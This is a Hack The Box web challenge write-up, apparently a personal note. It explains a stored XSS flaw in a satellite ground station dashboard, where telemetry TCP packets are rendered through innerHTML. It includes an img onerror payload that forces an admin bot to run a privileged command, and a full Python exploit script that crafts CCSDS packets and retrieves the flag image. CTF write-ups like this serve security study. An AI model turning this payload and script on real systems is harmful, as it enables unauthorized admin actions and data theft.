---
type: challenge
platform: Hack The Box
category: "web"
difficulty: "medium"
status: Documents
date_started: 2026-08-07
date_completed: 2026-08-07
tags:
  - htb
  - challenge
---

# Groundstation Breach

## Overview

**Category:** web
**Difficulty:** medium
**Platform:** Hack The Box
**Date:** 2026-08-07

> [!note] Challenge Scenario
>
> > A new ground station control system has been deployed to support satellite operations. The team behind it claims everything is working as intended, but unusual behavior suggests there may be more beneath the surface. Investigate the system and uncover what was overlooked.
>
> English summary: A satellite ground station dashboard built with Flask + SocketIO exposes two ports: a web interface (port 5000) and a raw telemetry TCP port (port 9000). An admin bot (Playwright Chromium) stays logged in on the dashboard. The goal is to exploit a vulnerability to trigger a privileged command that renders the flag onto an image.

## Enumeration

> [!warning] Not recorded
> No enumeration / reconnaissance steps were recorded in this writeup.

## Vulnerability

### Architecture

The application has three main components:

1. **Web server (Flask + SocketIO, port 5000)**: Serves the dashboard, handles admin login (`/api/login`), provides an admin-only `/api/command` endpoint (with `acquire_image` command that draws the flag onto a PNG), and an unauthenticated `/api/telemetry` endpoint that returns all stored telemetry data including images.

2. **Telemetry TCP server (port 9000)**: Accepts raw binary packets, validates them against the CCSDS space packet format, and stores them in shared `telemetry_data`. Valid packets go to `raw_packets`, invalid ones to `invalid_packets`.

3. **Admin bot (bot.py)**: Logs in with the admin secret, receives an `httponly` + `samesite='Strict'` cookie, and stays on the dashboard page indefinitely, receiving WebSocket `telemetry_update` broadcasts every second.

### CCSDS Packet Validation

The server validates incoming TCP packets as CCSDS space packets:

- Minimum 6 bytes
- `version = (data[0] & 0xE0) >> 5` must be 0
- `pkt_type = (data[0] & 0x10) >> 4` must be 0
- `pkt_len = int.from_bytes(data[4:6], 'big')` and `pkt_len + 7 == len(data)`

### ASCII Rendering

Raw packet bytes are converted to an ASCII representation:

```python
ascii_data = ''.join(chr(b) if 32 <= b < 127 else '.' for b in data)
```

Bytes 32-126 become their ASCII character; everything else becomes `.`.

### The Vulnerability — Stored XSS via innerHTML

In `index.html` (line 835), the `updateDisplay` function renders packet ASCII data using `innerHTML`:

```javascript
if (p.ascii) {
  var asc = document.createElement("span");
  asc.className = "pkt-ascii";
  asc.innerHTML = p.ascii; // Stored XSS!
  e.appendChild(asc);
}
```

Since `p.ascii` is derived from raw TCP input (preserving all printable ASCII characters), an attacker can inject arbitrary HTML/JavaScript by sending a crafted packet to the telemetry TCP port. The payload is broadcast to all connected clients (including the admin bot) via WebSocket `telemetry_update` events.

### Exploitation Path

1. The admin cookie is `httponly` + `samesite='Strict'`, so it cannot be stolen via `document.cookie` or sent cross-origin.
2. However, XSS running in the admin's browser context makes same-origin requests that automatically include the cookie.
3. The `acquire_image` command (admin-only) draws the flag onto a PNG and stores it in `telemetry_data["images"]`.
4. The `/api/telemetry` endpoint returns all telemetry data (including images) to ANY user — no authentication required.
5. Therefore: trigger `acquire_image` via XSS, then poll `/api/telemetry` to retrieve the flag image.

## Exploitation

### Step 1: Craft a valid CCSDS packet with XSS payload

The XSS payload must consist entirely of printable ASCII bytes (32-126) to survive the ASCII rendering filter. Using `<img src=x onerror="...">` since `innerHTML` doesn't execute `<script>` tags:

```html
<img
  src="x"
  onerror="fetch('/api/command',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({command:'acquire_image'})})"
/>
```

This is embedded as the body of a valid CCSDS packet. The 6-byte header contains non-printable bytes that render as dots (`.`), harmlessly preceding the HTML tag.

### Step 2: Send the packet to the telemetry TCP port

The crafted packet is sent via raw TCP to port 9000. It passes CCSDS validation and is stored in `raw_packets` (the "valid" tab, which is the default view).

### Step 3: Admin bot triggers the payload

Within 1 second, the WebSocket broadcast pushes the new packet to all connected clients. The admin bot's browser renders the packet's `ascii` field via `innerHTML`, triggering the `onerror` handler. The `fetch` call to `/api/command` is same-origin, so the `httponly`/`samesite='Strict'` cookie is automatically included.

### Step 4: Retrieve the flag image

The `acquire_image` command executes server-side, drawing the flag text onto a PNG and storing it in `telemetry_data["images"]`. The attacker polls the unauthenticated `/api/telemetry` endpoint and retrieves the base64-encoded PNG.

```python
#!/usr/bin/env python3
"""
Groundstation Breach exploit.
Stored XSS via telemetry TCP port -> admin bot executes -> acquire_image.
Flag PNG stored in telemetry_data["images"], readable via unauthenticated /api/telemetry.
"""
import socket, sys, time, json, base64, urllib.request


def build_ccsds(payload_ascii: bytes) -> bytes:
    body = payload_ascii
    total = 6 + len(body)
    pkt_len = total - 7
    header = bytes([
        0x00, 0x01, 0xC0, 0x00,
        (pkt_len >> 8) & 0xFF, pkt_len & 0xFF,
    ])
    return header + body

def main():
    host, web_port, tcp_port = sys.argv[1], int(sys.argv[2]), int(sys.argv[3])
    base_url = f"http://{host}:{web_port}"

    # Check current images
    resp = urllib.request.urlopen(f"{base_url}/api/telemetry", timeout=10)
    data = json.loads(resp.read())
    initial_images = len(data.get("images", []))


    # Build XSS payload — all printable ASCII
    js = ("fetch('/api/command',{method:'POST',headers:{'Content-Type':'application/json'},"
          "body:JSON.stringify({command:'acquire_image'})})")
    payload = ('<img src=x onerror="' + js + '">').encode()
    pkt = build_ccsds(payload)

    # Send via telemetry TCP
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(5)
    s.connect((host, tcp_port))
    s.sendall(pkt)
    s.close()

    # Poll for new image
    for i in range(30):
        time.sleep(2)
        resp = urllib.request.urlopen(f"{base_url}/api/telemetry", timeout=10)
        data = json.loads(resp.read())
        images = data.get("images", [])
        if len(images) > initial_images:
            img_bytes = base64.b64decode(images[-1]["data"])
            with open("flag_image.png", "wb") as f:
                f.write(img_bytes)
            print(f"Flag image saved! ({len(img_bytes)} bytes)")
            return


if __name__ == '__main__':
    main()
```

> [!info] Tools Used
>
> - `python3`
> - `socket`
> - `urllib`

## Flag

`HTB{...}`
